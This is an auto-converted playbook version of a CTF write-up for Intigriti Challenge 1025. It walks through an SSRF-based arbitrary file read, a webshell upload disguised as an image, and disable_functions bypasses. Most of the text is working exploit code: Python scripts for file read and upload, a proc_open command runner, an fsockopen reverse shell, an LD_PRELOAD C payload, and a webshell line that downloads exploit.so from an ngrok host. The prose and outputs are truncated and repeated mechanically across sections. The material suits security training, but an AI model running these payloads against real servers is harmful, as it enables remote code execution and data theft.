# Intigriti Challenge 1025

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ACD7ADFF03A3AB00`
> Repository: siunam321/CTF-Writeups
> Original path: Intigriti-Challenge/1025/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Intigriti-Challenge/1025/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Table of Contents Enumeration Arbitrary File Read Arbitrary File Upload Bypass disable_functions via proc_open Bypass disable_functions via LD_PRELOAD Trick Exploitation Conclusion

## Concept

Table of Contents Enumeration Arbitrary File Read Arbitrary File Upload Bypass disable_functions via proc_open Bypass disable_functions via LD_PRELOAD Trick Exploitation Conclusion

## Objective

Reproduce the documented solution for Intigriti Challenge 1025 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Arbitrary File Read
- Arbitrary File Read (command 2)
- Arbitrary File Read (command 3)

## Tools

nmap, curl, netcat, python, file

## Phases

### enumeration: Enumeration

/challenge.php: In here, we can enter an image URL. Let's try a dummy URL! When we clicked the "Fetch Resource" button, it'll send a GET request to /challenge.php with parameter url. Hmm... Maybe this feature is vulnerable to SSRF (Server-Side Request Forgery), which allows attackers to make different requests to internal services? Let's try to fetch http://localhost/! Hmm... "access to localhost is not allowed"? Also, since the application is written in PHP, this importer feature might be using

Documented artifact:
php://filter/convert.iconv.UTF8.CSISO2022KR|[...]|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.base64-decode/resource=php://temp,http

**Expected:** ┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|13:39:00(HKT)]
└> /opt/php_filter_chain_generator/php_filter_chain_generator.py --chain ''
[+] The following gadget chain will generate the following code :  (base64 value: PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID4)
php://filter/convert.iconv.UTF8.CSISO2022KR|[...]|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.base64-decode/resource=php://temp

### analysis: Arbitrary File Read

According to curl_init parameter documentation, the url parameter supports file:// protocol by default, because PHP config directive open_basedir is not set by default. The file:// protocol allows us to read arbitrary files like this: But how can we bypass the http string check? Well, it's actually very simple. We can just append the string into a HTTP query string like this: By doing so, PHP's cURL library parses the URL like this: Protocol: file:// File path: /etc/passwd HTTP query string: htt

```bash
file:///etc/passwd
```

**Expected:** ┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|14:09:01(HKT)]
└> python3 read_files.py '/etc/passwd'
[+] File content:
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
[...]
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|14:14:41(HKT)]
└> python3 read_files.py '/var/www/html/'
[+] File content:
uploads
partials
upload_shoppix_images.php
index.php
challenge.php
public
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|14:29:22(HKT)]
└> python3 read_files.py --output challenge.php '/var/www/html/challenge.php'
[+] The file's content has been written to path challenge.php
...
if (isset($_GET['url'])) {
    $url = $_GET['url'];

    if (stripos($url, 'http') === false) {
        die("Invalid URL: must include 'http'");
    }
    [...]
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    
    if ($response === false) {
        echo "cURL Error: " . curl_error($ch) . "";
    } else {
        echo "Fetched con

### analysis: Arbitrary File Read (command 2)

According to curl_init parameter documentation, the url parameter supports file:// protocol by default, because PHP config directive open_basedir is not set by default. The file:// protocol allows us to read arbitrary files like this: But how can we bypass the http string check? Well, it's actually very simple. We can just append the string into a HTTP query string like this: By doing so, PHP's cURL library parses the URL like this: Protocol: file:// File path: /etc/passwd HTTP query string: htt

```bash
file:///etc/passwd?http
```

**Expected:** ┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|14:09:01(HKT)]
└> python3 read_files.py '/etc/passwd'
[+] File content:
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
[...]
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|14:14:41(HKT)]
└> python3 read_files.py '/var/www/html/'
[+] File content:
uploads
partials
upload_shoppix_images.php
index.php
challenge.php
public
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|14:29:22(HKT)]
└> python3 read_files.py --output challenge.php '/var/www/html/challenge.php'
[+] The file's content has been written to path challenge.php
...
if (isset($_GET['url'])) {
    $url = $_GET['url'];

    if (stripos($url, 'http') === false) {
        die("Invalid URL: must include 'http'");
    }
    [...]
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    
    if ($response === false) {
        echo "cURL Error: " . curl_error($ch) . "";
    } else {
        echo "Fetched con

### analysis: Arbitrary File Read (command 3)

According to curl_init parameter documentation, the url parameter supports file:// protocol by default, because PHP config directive open_basedir is not set by default. The file:// protocol allows us to read arbitrary files like this: But how can we bypass the http string check? Well, it's actually very simple. We can just append the string into a HTTP query string like this: By doing so, PHP's cURL library parses the URL like this: Protocol: file:// File path: /etc/passwd HTTP query string: htt

```python
import argparse
import requests
from bs4 import BeautifulSoup

BASE_URL = 'https://challenge-1025.intigriti.io'
CHALLENGE_ENDPOINT = f'{BASE_URL}/challenge.php'

def readFile(filePath, protocol='file://', outputFile=None):
    parameter = { 'url': f'{protocol}{filePath}?http' }
    soup = BeautifulSoup(requests.get(CHALLENGE_ENDPOINT, params=parameter).text, 'html.parser')
    if (preElement := soup.find('pre')) is None:
        print(f'[-] File does not exist')
        return
    
    fileContent = preElement.text.strip()

    if outputFile is None:
        print(f'[+] File content:\n{fileContent}')
        return
    
    with open(outputFile, 'w') as file:
        file.write(fileContent)
        print(f'[+] The file\'s content has been written to path {outputFile}')
        return

if __name__ == '__main__':
    argumentParser = argparse.ArgumentParser()
    argumentParser.add_argument('-u', '--url', default=CHALLENGE_ENDPOINT, help=f'The URL of the challenge endpoint. Default: {CHALLENGE_ENDPOINT}', required=False)
    argumentParser.add_argument('-o', '--output', help='The output filename.', required=False)
    argumentParser.add_argument('filePath', help='The absolute file path of a file that you want to read.')

    arguments = argumentParser.parse_args()
    if arguments.url != CHALLENGE_ENDPOINT:
        CHALLENGE_ENDPOINT = arguments.url

    readFile(arguments.filePath, outputFile=arguments.output)
```

**Expected:** ┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|14:09:01(HKT)]
└> python3 read_files.py '/etc/passwd'
[+] File content:
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
[...]
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|14:14:41(HKT)]
└> python3 read_files.py '/var/www/html/'
[+] File content:
uploads
partials
upload_shoppix_images.php
index.php
challenge.php
public
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|14:29:22(HKT)]
└> python3 read_files.py --output challenge.php '/var/www/html/challenge.php'
[+] The file's content has been written to path challenge.php
...
if (isset($_GET['url'])) {
    $url = $_GET['url'];

    if (stripos($url, 'http') === false) {
        die("Invalid URL: must include 'http'");
    }
    [...]
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    
    if ($response === false) {
        echo "cURL Error: " . curl_error($ch) . "";
    } else {
        echo "Fetched con

### exploitation: Arbitrary File Upload

In this PHP script, if the request method is POST, it'll check our request's file's MIME type is type image, and the filename includes .png, .jpg, or .jpeg (case-insensitive): Let's say our request's file MIME type is image/png, and the filename is foo.png, it'll move our file's temporary path (tmp_name) to path uploads/: With that said, this PHP script is vulnerable to arbitrary file upload! Also, the validations can be very easily bypassed by making our request's file MIME type's type is image

```bash
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|14:38:59(HKT)]
└> curl https://challenge-1025.intigriti.io/upload_shoppix_images.php

403 Forbidden

Forbidden
You don't have permission to access this resource.

Apache/2.4.65 (Debian) Server at challenge-1025.intigriti.io Port 8080
```

**Expected:** python3 read_files.py '/etc/apache2/sites-enabled/'                    
[+] File content:
000-default.conf
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|14:45:17(HKT)]
└> python3 read_files.py '/etc/apache2/sites-enabled/000-default.conf'
[+] File content:

    [...]
    
        
            Require all denied
        
        Require all granted
    </F

### exploitation: Arbitrary File Upload (command 2)

In this PHP script, if the request method is POST, it'll check our request's file's MIME type is type image, and the filename includes .png, .jpg, or .jpeg (case-insensitive): Let's say our request's file MIME type is image/png, and the filename is foo.png, it'll move our file's temporary path (tmp_name) to path uploads/: With that said, this PHP script is vulnerable to arbitrary file upload! Also, the validations can be very easily bypassed by making our request's file MIME type's type is image

```python
import argparse
import requests
from io import BytesIO

BASE_URL = 'https://challenge-1025.intigriti.io'
ARBITRARY_FILE_UPLOAD_ENDPOINT = f'{BASE_URL}/upload_shoppix_images.php'
DEFAULT_UPLOAD_FILENAME = 'webshell.png.php'
GIF_FILE_SIGNATURE = 'GIF89a'
UPLOAD_DIRECTORY = 'uploads'

def uploadPhpFile(filename, phpCode):
    if filename is None:
        filename = DEFAULT_UPLOAD_FILENAME

    webshellPayload = f''
    print(f'[*] Webshell payload:\n{webshellPayload}')

    fileContentByte = BytesIO(f'{GIF_FILE_SIGNATURE}\n{webshellPayload}'.encode())
    file = {'image': (filename, fileContentByte)}
    header = { 'is-shoppix-admin': 'true' }
    response = requests.post(ARBITRARY_FILE_UPLOAD_ENDPOINT, files=file, headers=header)
    if response.status_code != 200:
        print('[-] Failed to upload the file')
        exit()
    if '✅' not in response.text:
        print(f'[-] Failed to upload the file. Response text:\n{response.text}')
        exit()
    
    uploadedFilePath = f'{UPLOAD_DIRECTORY}/{filename}'
    print(f'[+] The file has been uploaded to {uploadedFilePath}')
    return uploadedFilePath

def readUploadedFile(filePath):
    response = requests.get(f'{BASE_URL}/{filePath}')
    if response.status_code != 200:
        print('[-] Unable to read the uploaded file')
        exit()

    print(f'[+] Response text:\n{response.text.strip()}')

if __name__ == '__main__':
    argumentParser = argparse.ArgumentParser()
    argumentParser.add_argument('-u', '--url', default=ARBITRARY_FILE_UPLOAD_ENDPOINT, help=f'The URL of the arbitrary file upload endpoint. Default: {ARBITRARY_FILE_UPLOAD_ENDPOINT}', required=False)
    argumentParser.add_argument('-f', '--filename', default=DEFAULT_UPLOAD_FILENAME, help=f'The upload filename. Default: {DEFAULT_UPLOAD_FILENAME}', required=False)
    argumentParser.add_argument('phpCode', help='The file content of the file.')

    arguments = argumentParser.parse_args()
    if arguments.url != ARBITRARY_FILE_UPLOAD_ENDPOINT:
        ARBITRARY_FILE_UPLOAD_ENDPOINT = arguments.url

    uploadedFilePath = uploadPhpFile(arguments.filename, arguments.phpCode)
    readUploadedFile(uploadedFilePath)
```

**Expected:** python3 read_files.py '/etc/apache2/sites-enabled/'                    
[+] File content:
000-default.conf
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|14:45:17(HKT)]
└> python3 read_files.py '/etc/apache2/sites-enabled/000-default.conf'
[+] File content:

    [...]
    
        
            Require all denied
        
        Require all granted
    </F

### exploitation: Arbitrary File Upload (command 3)

In this PHP script, if the request method is POST, it'll check our request's file's MIME type is type image, and the filename includes .png, .jpg, or .jpeg (case-insensitive): Let's say our request's file MIME type is image/png, and the filename is foo.png, it'll move our file's temporary path (tmp_name) to path uploads/: With that said, this PHP script is vulnerable to arbitrary file upload! Also, the validations can be very easily bypassed by making our request's file MIME type's type is image

```bash
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|15:19:02(HKT)]
└> python3 arbitrary_file_upload.py 'phpinfo();' | grep 'disable_functions'
disable_functionssystem,passthru,shell_exec,popen,execsystem,passthru,shell_exec,popen,exec
```

**Expected:** python3 read_files.py '/etc/apache2/sites-enabled/'                    
[+] File content:
000-default.conf
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|14:45:17(HKT)]
└> python3 read_files.py '/etc/apache2/sites-enabled/000-default.conf'
[+] File content:

    [...]
    
        
            Require all denied
        
        Require all granted
    </F

### exploitation: Bypass `disable_functions` via `proc_open`

To bypass this, we can try to find different functions that allow us to execute arbitrary OS commands. In PHP, there's a function called proc_open, which executes an OS command and open file pointers for input/output. Here's an example that execute OS command id and display the stdout (1)) buffer: Nice! We got RCE! We can even pop a reverse shell via function fsockopen!

```php
$process = proc_open("id", [ 1 => ["pipe", "w"] ], $pipes);
echo stream_get_contents($pipes[1]);
```

**Expected:** ┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|15:27:26(HKT)]
└> python3 arbitrary_file_upload.py '$process = proc_open("id", [ 1 => ["pipe", "w"] ], $pipes); echo stream_get_contents($pipes[1]);'
[*] Webshell payload:
 ["pipe", "w"] ], $pipes); echo stream_get_contents($pipes[1]);
?>
[+] The file has been uploaded to uploads/webshell.png.php
[+] Response text:
GIF89a
uid=33(www-data) gid=33(www-data) groups=33(www-data)

### exploitation: Bypass `disable_functions` via `proc_open` (command 2)

To bypass this, we can try to find different functions that allow us to execute arbitrary OS commands. In PHP, there's a function called proc_open, which executes an OS command and open file pointers for input/output. Here's an example that execute OS command id and display the stdout (1)) buffer: Nice! We got RCE! We can even pop a reverse shell via function fsockopen!

```php
$sock = fsockopen("", );
$process = proc_open("/bin/bash", array(0=>$sock, 1=>$sock, 2=>$sock), $pipes);
```

**Expected:** ┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|15:27:26(HKT)]
└> python3 arbitrary_file_upload.py '$process = proc_open("id", [ 1 => ["pipe", "w"] ], $pipes); echo stream_get_contents($pipes[1]);'
[*] Webshell payload:
 ["pipe", "w"] ], $pipes); echo stream_get_contents($pipes[1]);
?>
[+] The file has been uploaded to uploads/webshell.png.php
[+] Response text:
GIF89a
uid=33(www-data) gid=33(www-data) groups=33(www-data)

### exploitation: Bypass `disable_functions` via `LD_PRELOAD` Trick

It is also possible to bypass disable_functions via hijacking binary sendmail's function getuid. In PHP, the mail function will actually run binary sendmail (In UNIX system). Inside that binary, the function getuid is imported from a shared library, getuid_shadow.so. What if I tell you that we can control what library that the sendmail binary will import? In environment variable LD_PRELOAD, it can override the shared library's file path! Therefore, we can set LD_PRELOAD's value to be our malicio

```c
#include 
#include 
#include 

void payload() {
    const char* command = getenv("CMD");
    system(command);
}

int getuid() {
    if (getenv("LD_PRELOAD") == NULL) { return 0; }
    
    unsetenv("LD_PRELOAD");
    payload();
}
```

**Expected:** ┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|15:53:52(HKT)]
└> ngrok tcp 8000
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:12515 -> localhost:8000                             
[...]
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|16:01:30(HKT)]
└> python3 arbitrary_file_upload.py '$cmd = "id>/tmp/siunam_rce"; $tempFile = tempnam(sys_get_temp_dir(), "rce"); $content = file_get_contents("http://0.tcp.ap.ngrok.io:12515/exploit.so"); file_put_contents($tempFile, $content); putenv("CMD=$cmd"); putenv("LD_PRELOAD=$tempFile"); mail("", "", "", "", "");'
[*] Webshell payload:
/tmp/siunam_rce"; $tempFile = tempnam(sys_get_temp_dir(), "rce"); $content = file_get_contents("http://0.tcp.ap.ngrok.io:12515/exploit.so"); file_put_contents($tempFile, $content); putenv("CMD=$cmd"); putenv("LD_PRELOAD=$tempFile"); mail("", "", "", "", "");
?>
[+] The file has been uploaded to uploads/webshell.png.php
[+] Response text:
GIF89a
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|16:01:53(HKT)]
└> python3 read_files.py '/tmp/siunam_rce'
[+] File content:
uid=33(www-data) gid=33(www-data) groups=33(www-data)

### exploitation: Bypass `disable_functions` via `LD_PRELOAD` Trick (command 2)

It is also possible to bypass disable_functions via hijacking binary sendmail's function getuid. In PHP, the mail function will actually run binary sendmail (In UNIX system). Inside that binary, the function getuid is imported from a shared library, getuid_shadow.so. What if I tell you that we can control what library that the sendmail binary will import? In environment variable LD_PRELOAD, it can override the shared library's file path! Therefore, we can set LD_PRELOAD's value to be our malicio

```bash
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|15:49:56(HKT)]
└> gcc -c -fPIC exploit.c -o exploit && gcc --share exploit -o exploit.so
```

**Expected:** ┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|15:53:52(HKT)]
└> ngrok tcp 8000
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:12515 -> localhost:8000                             
[...]
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|16:01:30(HKT)]
└> python3 arbitrary_file_upload.py '$cmd = "id>/tmp/siunam_rce"; $tempFile = tempnam(sys_get_temp_dir(), "rce"); $content = file_get_contents("http://0.tcp.ap.ngrok.io:12515/exploit.so"); file_put_contents($tempFile, $content); putenv("CMD=$cmd"); putenv("LD_PRELOAD=$tempFile"); mail("", "", "", "", "");'
[*] Webshell payload:
/tmp/siunam_rce"; $tempFile = tempnam(sys_get_temp_dir(), "rce"); $content = file_get_contents("http://0.tcp.ap.ngrok.io:12515/exploit.so"); file_put_contents($tempFile, $content); putenv("CMD=$cmd"); putenv("LD_PRELOAD=$tempFile"); mail("", "", "", "", "");
?>
[+] The file has been uploaded to uploads/webshell.png.php
[+] Response text:
GIF89a
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|16:01:53(HKT)]
└> python3 read_files.py '/tmp/siunam_rce'
[+] File content:
uid=33(www-data) gid=33(www-data) groups=33(www-data)

### exploitation: Bypass `disable_functions` via `LD_PRELOAD` Trick (command 3)

It is also possible to bypass disable_functions via hijacking binary sendmail's function getuid. In PHP, the mail function will actually run binary sendmail (In UNIX system). Inside that binary, the function getuid is imported from a shared library, getuid_shadow.so. What if I tell you that we can control what library that the sendmail binary will import? In environment variable LD_PRELOAD, it can override the shared library's file path! Therefore, we can set LD_PRELOAD's value to be our malicio

```bash
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|15:53:53(HKT)]
└> python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

**Expected:** ┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|15:53:52(HKT)]
└> ngrok tcp 8000
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:12515 -> localhost:8000                             
[...]
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|16:01:30(HKT)]
└> python3 arbitrary_file_upload.py '$cmd = "id>/tmp/siunam_rce"; $tempFile = tempnam(sys_get_temp_dir(), "rce"); $content = file_get_contents("http://0.tcp.ap.ngrok.io:12515/exploit.so"); file_put_contents($tempFile, $content); putenv("CMD=$cmd"); putenv("LD_PRELOAD=$tempFile"); mail("", "", "", "", "");'
[*] Webshell payload:
/tmp/siunam_rce"; $tempFile = tempnam(sys_get_temp_dir(), "rce"); $content = file_get_contents("http://0.tcp.ap.ngrok.io:12515/exploit.so"); file_put_contents($tempFile, $content); putenv("CMD=$cmd"); putenv("LD_PRELOAD=$tempFile"); mail("", "", "", "", "");
?>
[+] The file has been uploaded to uploads/webshell.png.php
[+] Response text:
GIF89a
...
┌[siunam@~/ctf/Intigriti-Challenge/1025]-[2025/10/08|16:01:53(HKT)]
└> python3 read_files.py '/tmp/siunam_rce'
[+] File content:
uid=33(www-data) gid=33(www-data) groups=33(www-data)

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Intigriti-Challenge/1025/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Intigriti-Challenge/1025/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
